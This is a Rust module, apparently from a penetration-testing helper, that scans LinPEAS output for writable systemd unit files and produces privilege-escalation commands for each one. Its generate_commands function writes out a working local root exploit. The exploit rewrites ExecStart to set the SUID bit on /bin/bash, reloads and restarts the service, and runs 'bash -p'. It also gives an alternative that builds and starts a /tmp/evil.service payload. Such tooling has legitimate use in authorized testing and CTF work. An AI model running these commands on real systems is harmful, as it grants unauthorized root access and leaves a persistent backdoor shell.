//! Detect writable systemd .service/.timer files from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;
use crate::util::basename;

fn service_path_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(/(?:etc|lib|usr/lib)/systemd/\S+\.(?:service|timer))").unwrap())
}

fn perm_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^([-dlbcsp](?:[r-][w-][xsStT-]){3})").unwrap())
}

fn is_perm_writable(perm: &str) -> bool {
    let b = perm.as_bytes();
    b.len() >= 10 && (b[5] == b'w' || b[8] == b'w')
}

pub fn parse_systemd_section(section_text: &str) -> Vec<String> {
    let mut paths: Vec<String> = Vec::new();
    for line in section_text.lines() {
        let Some(m) = service_path_re().captures(line) else {
            continue;
        };
        let path = m[1].to_string();
        if let Some(perm_m) = perm_re().captures(line.trim()) {
            if !is_perm_writable(&perm_m[1]) {
                continue;
            }
        }
        if !paths.contains(&path) {
            paths.push(path);
        }
    }
    paths
}

fn service_name(service_path: &str) -> String {
    let mut base = basename(service_path).to_string();
    for ext in [".service", ".timer"] {
        if let Some(stripped) = base.strip_suffix(ext) {
            base = stripped.to_string();
            break;
        }
    }
    base
}

pub fn generate_commands(service_path: &str) -> Vec<String> {
    let name = service_name(service_path);
    vec![
        format!(
            "sed -i 's|ExecStart=.*|ExecStart=/bin/bash -c \"chmod +s /bin/bash\"|' {service_path}"
        ),
        "systemctl daemon-reload".to_string(),
        format!("systemctl restart {name}"),
        "/bin/bash -p".to_string(),
        "# OR create a fresh service payload:".to_string(),
        "echo '[Service]' > /tmp/evil.service".to_string(),
        "echo 'Type=oneshot' >> /tmp/evil.service".to_string(),
        "echo 'ExecStart=/bin/bash -c \"chmod +s /bin/bash\"' >> /tmp/evil.service".to_string(),
        "systemctl link /tmp/evil.service".to_string(),
        "systemctl start evil".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_systemd_section(section_text)
        .into_iter()
        .map(|path| Finding {
            service_path: Some(path.clone()),
            service_name: Some(basename(&path).to_string()),
            severity: "CRITICAL".to_string(),
            ftype: "systemd_service".to_string(),
            commands: generate_commands(&path),
            ..Default::default()
        })
        .collect()
}
